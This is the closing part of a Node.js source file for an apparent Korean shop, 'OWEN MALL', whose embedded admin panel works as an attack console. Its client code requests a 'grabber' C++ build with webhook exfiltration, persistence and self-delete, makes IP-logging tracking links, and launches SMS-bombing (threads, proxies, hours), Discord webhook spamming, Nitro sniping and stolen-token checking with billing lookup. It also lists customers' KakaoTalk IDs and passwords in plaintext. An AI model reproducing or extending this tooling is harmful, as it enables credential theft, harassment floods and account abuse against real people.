  'document.getElementById("logoutBtn").addEventListener("click", async function () {',
  ' try { await api("/api/logout", { method: "POST" }); } catch (e) {}',
  ' adminToken = ""; adminRole = "";',
  ' sessionStorage.removeItem("adminToken");',
  ' sessionStorage.removeItem("adminRole");',
  ' setAuthUI(false); applyRole("");',
  ' switchTab("login");',
  '});',
  'async function refreshOrders() {',
  ' try {',
  ' const list = await api("/api/admin/orders");',
  ' const el = document.getElementById("orderList");',
  ' el.replaceChildren();',
  ' list.forEach(function (o) {',
  ' const row = document.createElement("div");',
  ' row.style.padding = "6px 0"; row.style.borderBottom = "1px solid var(--border)";',
  ' let line = o.orderId + " | " + o.productName + " | " + o.status + " | " + o.code + " | key " + (o.unlockKey || "-");',
  ' if (o.by) line += " | by " + o.by;',
  ' if (o.kakaoId) line += " | kakao " + o.kakaoId + " / " + o.kakaoPw;',
  ' if (o.note) line += " | note " + o.note;',
  ' row.textContent = line;',
  ' if (!o.paid) {',
  ' const b = document.createElement("button");',
  ' b.className = "secondary sm"; b.textContent = "입금확인"; b.style.marginLeft = "10px";',
  ' b.onclick = async function () {',
  ' await api("/api/admin/confirm", { method: "POST", body: JSON.stringify({ orderId: o.orderId }) });',
  ' refreshOrders();',
  ' };',
  ' row.appendChild(b);',
  ' }',
  ' el.appendChild(row);',
  ' });',
  ' if (!list.length) el.textContent = "-";',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("refreshOrders").addEventListener("click", refreshOrders);',
  'async function refreshProductAdmin() {',
  ' try {',
  ' const list = await api("/api/admin/products");',
  ' const el = document.getElementById("productAdmin");',
  ' el.replaceChildren();',
  ' list.forEach(function (p) {',
  ' const box = document.createElement("div");',
  ' box.style.borderBottom = "1px solid var(--border)";',
  ' box.style.padding = "14px 0"; box.style.display = "grid"; box.style.gap = "8px";',
  ' const idLine = document.createElement("div");',
  ' idLine.textContent = "id: " + p.id;',
  ' idLine.style.color = "var(--muted)"; idLine.style.fontSize = "11px";',
  ' const nameIn = document.createElement("input");',
  ' nameIn.value = p.name; nameIn.placeholder = "이름"; nameIn.style.marginBottom = "0";',
  ' const priceIn = document.createElement("input");',
  ' priceIn.type = "number"; priceIn.value = p.price; priceIn.placeholder = "가격"; priceIn.style.marginBottom = "0";',
  ' const descIn = document.createElement("input");',
  ' descIn.value = p.desc; descIn.placeholder = "설명"; descIn.style.marginBottom = "0";',
  ' const reqLabel = document.createElement("label");',
  ' reqLabel.style.marginBottom = "0"; reqLabel.style.display = "flex"; reqLabel.style.alignItems = "center"; reqLabel.style.gap = "8px";',
  ' const reqIn = document.createElement("input");',
  ' reqIn.type = "checkbox"; reqIn.checked = !!p.requiresAccount; reqIn.style.width = "auto"; reqIn.style.marginBottom = "0";',
  ' reqLabel.append(reqIn, document.createTextNode(" 카톡 계정 입력 받기"));',
  ' const rowBtns = document.createElement("div"); rowBtns.className = "row";',
  ' const saveBtn = document.createElement("button"); saveBtn.className = "primary sm"; saveBtn.textContent = "저장";',
  ' saveBtn.onclick = async function () {',
  ' try {',
  ' await api("/api/admin/products/" + encodeURIComponent(p.id), {',
  ' method: "PUT",',
  ' body: JSON.stringify({ name: nameIn.value.trim(), price: Number(priceIn.value), desc: descIn.value.trim(), requiresAccount: reqIn.checked })',
  ' });',
  ' toast("저장 완료: " + p.id);',
  ' loadProducts();',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' const delBtn = document.createElement("button"); delBtn.className = "secondary sm"; delBtn.textContent = "삭제";',
  ' delBtn.onclick = async function () {',
  ' try {',
  ' await api("/api/admin/products/" + encodeURIComponent(p.id), { method: "DELETE" });',
  ' toast("삭제 완료");',
  ' refreshProductAdmin();',
  ' loadProducts();',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' rowBtns.append(saveBtn, delBtn);',
  ' box.append(idLine, nameIn, priceIn, descIn, reqLabel, rowBtns);',
  ' el.appendChild(box);',
  ' });',
  ' if (!list.length) el.textContent = "-";',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("refreshProducts").addEventListener("click", refreshProductAdmin);',
  'document.getElementById("uploadBtn").addEventListener("click", async function () {',
  ' const id = document.getElementById("upId").value.trim();',
  ' const f = document.getElementById("upFile").files[0];',
  ' if (!id || !f) { toast("상품 id와 파일을 넣어", false); return; }',
  ' try {',
  ' const b64 = await new Promise(function (res, rej) {',
  ' const r = new FileReader();',
  ' r.onload = function () { res(String(r.result).split(",")[1]); };',
  ' r.onerror = rej;',
  ' r.readAsDataURL(f);',
  ' });',
  ' const up = await api("/api/admin/upload", { method: "POST", body: JSON.stringify({ name: f.name, mime: f.type, dataBase64: b64 }) });',
  ' await api("/api/admin/products/" + encodeURIComponent(id) + "/attach", { method: "POST", body: JSON.stringify({ fileId: up.fileId }) });',
  ' const out = document.getElementById("uploadOut"); out.classList.remove("hidden");',
  ' out.textContent = "완료 — " + id + " 에 " + f.name + " 연결됨 (" + up.size + " bytes)";',
  ' toast("업로드 + 연결 완료");',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("addProductBtn").addEventListener("click", async function () {',
  ' try {',
  ' const price = Number(document.getElementById("npPrice").value);',
  ' if (!(price > 0)) { toast("가격은 0보다 커야 함", false); return; }',
  ' const body = {',
  ' id: document.getElementById("npId").value.trim(),',
  ' name: document.getElementById("npName").value.trim(),',
  ' price: price,',
  ' desc: document.getElementById("npDesc").value.trim(),',
  ' requiresAccount: document.getElementById("npReq").checked',
  ' };',
  ' await api("/api/admin/products", { method: "POST", body: JSON.stringify(body) });',
  ' toast("상품 등록 완료"); loadProducts(); refreshProductAdmin();',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("grabberBuild").addEventListener("click", async function () {',
  ' try {',
  ' const webhook = document.getElementById("grabberWebhook").value.trim();',
  ' const name = document.getElementById("grabberName").value.trim() || "grabber";',
  ' const persist = document.getElementById("grabberPersist").checked;',
  ' const selfdelete = document.getElementById("grabberSelfDelete").checked;',
  ' const res = await fetch("/api/grabber", {',
  ' method: "POST",',
  ' headers: { "Content-Type": "application/json", "x-admin-token": adminToken },',
  ' body: JSON.stringify({ webhook: webhook, persist: persist, selfdelete: selfdelete })',
  ' });',
  ' if (!res.ok) throw new Error(res.status + " " + await res.text());',
  ' const blob = await res.blob();',
  ' const url = URL.createObjectURL(blob);',
  ' const a = document.createElement("a"); a.href = url; a.download = name + ".cpp";',
  ' document.body.appendChild(a); a.click(); a.remove(); URL.revokeObjectURL(url);',
  ' toast("다운로드 완료");',
  ' } catch (e) { toast("에러: " + e.message, false); }',
  '});',
  'async function refreshLinks() {',
  ' try {',
  ' const links = await api("/api/links");',
  ' const el = document.getElementById("ipList");',
  ' if (links.length) {',
  ' el.textContent = links.map(function (l) { return l.id + " → " + l.url + " (" + l.visits + "회)"; }).join("\\n");',
  ' } else { el.textContent = "-"; }',
  ' document.getElementById("ipTotal").textContent = links.reduce(function (a, b) { return a + b.visits; }, 0);',
  ' } catch (e) {}',
  '}',
  'document.getElementById("ipCreate").addEventListener("click", async function () {',
  ' try {',
  ' const r = await api("/api/links", { method: "POST", body: JSON.stringify({ url: document.getElementById("ipUrl").value.trim(), webhook: document.getElementById("ipWebhook").value.trim() }) });',
  ' toast("생성: " + r.shortUrl); refreshLinks();',
  ' } catch (e) { toast("에러: " + e.message, false); }',
  '});',
  'document.getElementById("ipRefresh").addEventListener("click", refreshLinks);',
  'document.getElementById("ipClear").addEventListener("click", async function () {',
  ' try { await api("/api/iplogs", { method: "DELETE" }); refreshLinks(); } catch (e) {}',
  '});',
  'async function refreshAccounts() {',
  ' try {',
  ' const info = await api("/api/admin/info");',
  ' document.getElementById("acctList").textContent = info.accounts.map(function (a) {',
  ' return a.username + " | " + a.role + " | " + new Date(a.createdAt).toLocaleString();',
  ' }).join("\\n");',
  ' const h = Math.floor(info.nextRotationMs / 3600000);',
  ' const m = Math.floor((info.nextRotationMs % 3600000) / 60000);',
  ' document.getElementById("autoKeys").textContent = "문자 키: " + info.smsPassword + "\\n토큰 키: " + info.tokenPassword + "\\n다음 회전: " + h + "시간 " + m + "분";',
  ' } catch (e) {',
  ' document.getElementById("acctList").textContent = "로그인 필요";',
  ' document.getElementById("autoKeys").textContent = "로그인 필요";',
  ' }',
  '}',
  'document.getElementById("createAcctBtn").addEventListener("click", async function () {',
  ' try {',
  ' const body = {',
  ' username: document.getElementById("newAcctUser").value.trim(),',
  ' password: document.getElementById("newAcctPass").value.trim(),',
  ' role: document.getElementById("newAcctRole").value.trim()',
  ' };',
  ' await api("/api/admin/accounts", { method: "POST", body: JSON.stringify(body) });',
  ' toast("계정 생성 완료"); refreshAccounts();',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("changePassBtn").addEventListener("click", async function () {',
  ' try {',
  ' const body = {',
  ' username: document.getElementById("chgUser").value.trim(),',
  ' password: document.getElementById("chgPass").value.trim()',
  ' };',
  ' await api("/api/admin/password", { method: "POST", body: JSON.stringify(body) });',
  ' toast("비밀번호 변경 완료");',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'const logBoxes = { sms: "smsLog", webhook: "whLog", nitro: "nitroLog", token: "tokenLog" };',
  'const seenIds = { sms: 0, webhook: 0, nitro: 0, token: 0 };',
  'function appendLogLine(kind, text) {',
  ' const box = document.getElementById(logBoxes[kind]);',
  ' if (!box) return;',
  ' const line = document.createElement("div");',
  ' if (text.indexOf("[+]") === 0) line.style.color = "var(--ok)";',
  ' else if (text.indexOf("[-]") === 0) line.style.color = "var(--err)";',
  ' else line.style.color = "var(--muted)";',
  ' line.textContent = text;',
  ' box.appendChild(line);',
  ' while (box.childNodes.length > 600) box.removeChild(box.firstChild);',
  ' box.scrollTop = box.scrollHeight;',
  '}',
  'async function pollStatus() {',
  ' try {',
  ' const qs = Object.keys(seenIds).map(function (k) { return "since_" + k + "=" + seenIds[k]; }).join("&");',
  ' const s = await api("/api/job/status?" + qs);',
  ' ["sms", "webhook", "nitro", "token"].forEach(function (k) {',
  ' const svc = s[k];',
  ' if (!svc) return;',
  ' if (svc.seq) seenIds[k] = svc.seq;',
  ' (svc.logs || []).forEach(function (line) { appendLogLine(k, line); });',
  ' });',
  ' document.getElementById("smsOk").textContent = s.sms.sent;',
  ' document.getElementById("smsFail").textContent = s.sms.fail;',
  ' document.getElementById("smsTotal").textContent = s.sms.sent + s.sms.fail;',
  ' document.getElementById("whOk").textContent = s.webhook.sent;',
  ' document.getElementById("whFail").textContent = s.webhook.fail;',
  ' document.getElementById("whTotal").textContent = s.webhook.sent + s.webhook.fail;',
  ' document.getElementById("tokOk").textContent = s.token.valid;',
  ' document.getElementById("tokFail").textContent = s.token.invalid;',
  ' document.getElementById("tokTotal").textContent = s.token.valid + s.token.invalid;',
  ' document.querySelectorAll("[data-start]").forEach(function (b) {',
  ' const kind = b.dataset.start;',
  ' if (s[kind]) b.disabled = !!s[kind].running;',
  ' });',
  ' document.querySelectorAll("[data-stop]").forEach(function (b) {',
  ' const kind = b.dataset.stop;',
  ' if (s[kind]) b.disabled = !s[kind].running;',
  ' });',
  ' } catch (e) {}',
  '}',
  'document.querySelectorAll("[data-start]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' const kind = b.dataset.start;',
  ' let body = {};',
  ' if (kind === "sms") {',
  ' body = {',
  ' phones: document.getElementById("smsTargets").value,',
  ' proxies: document.getElementById("smsProxies").value,',
  ' skip: document.getElementById("smsExclude").value,',
  ' threads: Number(document.getElementById("smsThreads").value) || 150,',
  ' delay: Number(document.getElementById("smsDelay").value) || 50,',
  ' hours: Number(document.getElementById("smsHours").value) || 24',
  ' };',
  ' } else if (kind === "webhook") {',
  ' body = {',
  ' urls: document.getElementById("whUrls").value,',
  ' msgs: document.getElementById("whMessages").value,',
  ' count: Number(document.getElementById("whCount").value) || 10,',
  ' threads: Number(document.getElementById("whThreads").value) || 10,',
  ' embed: document.getElementById("whEmbed").checked',
  ' };',
  ' } else if (kind === "nitro") {',
  ' body = {',
  ' tokens: document.getElementById("nitroTokens").value,',
  ' channels: document.getElementById("nitroChannels").value,',
  ' keyword: document.getElementById("nitroKeyword").value',
  ' };',
  ' } else if (kind === "token") {',
  ' body = {',
  ' tokens: document.getElementById("tcTokens").value,',
  ' billing: document.getElementById("tcPayment").checked',
  ' };',
  ' }',
  ' try {',
  ' await api("/api/job/" + kind + "/start", { method: "POST", body: JSON.stringify(body) });',
  ' toast(kind + " 시작");',
  ' pollStatus();',
  ' } catch (e) { toast("에러: " + e.message, false); }',
  ' });',
  '});',
  'document.querySelectorAll("[data-stop]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' const kind = b.dataset.stop;',
  ' try { await api("/api/job/" + kind + "/stop", { method: "POST", body: "{}" }); toast(kind + " 중지"); pollStatus(); } catch (e) {}',
  ' });',
  '});',
  'document.querySelectorAll("[data-clear-log]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' const kind = b.dataset.clearLog;',
  ' try {',
  ' await api("/api/job/" + kind + "/log", { method: "DELETE" });',
  ' const box = document.getElementById(logBoxes[kind]);',
  ' if (box) box.innerHTML = "";',
  ' toast("로그 삭제");',
  ' } catch (e) {}',
  ' });',
  '});',
  'applyRole(adminToken ? adminRole : "");',
  'if (adminToken) { setAuthUI(true); switchTab("shop"); pollStatus(); setInterval(pollStatus, 2000); }',
  'else { switchTab("login"); loadProducts(); }',
  '</script>',
  '</body>',
  '</html>'
].join('\n');

/* ── 라우트 ── */
app.get('/', (req, res) => res.type('html').send(HTML));
app.use((err, req, res, next) => {
  console.error('[err]', err.message);
  if (res.headersSent) return next(err);
  res.status(500).json({ error: 'internal error' });
});

const server = app.listen(PORT, HOST, () => console.log('[STARTUP] OWEN MALL on ' + HOST + ':' + PORT));
server.on('error', (e) => { console.error('[SERVER ERR]', e); process.exit(1); });

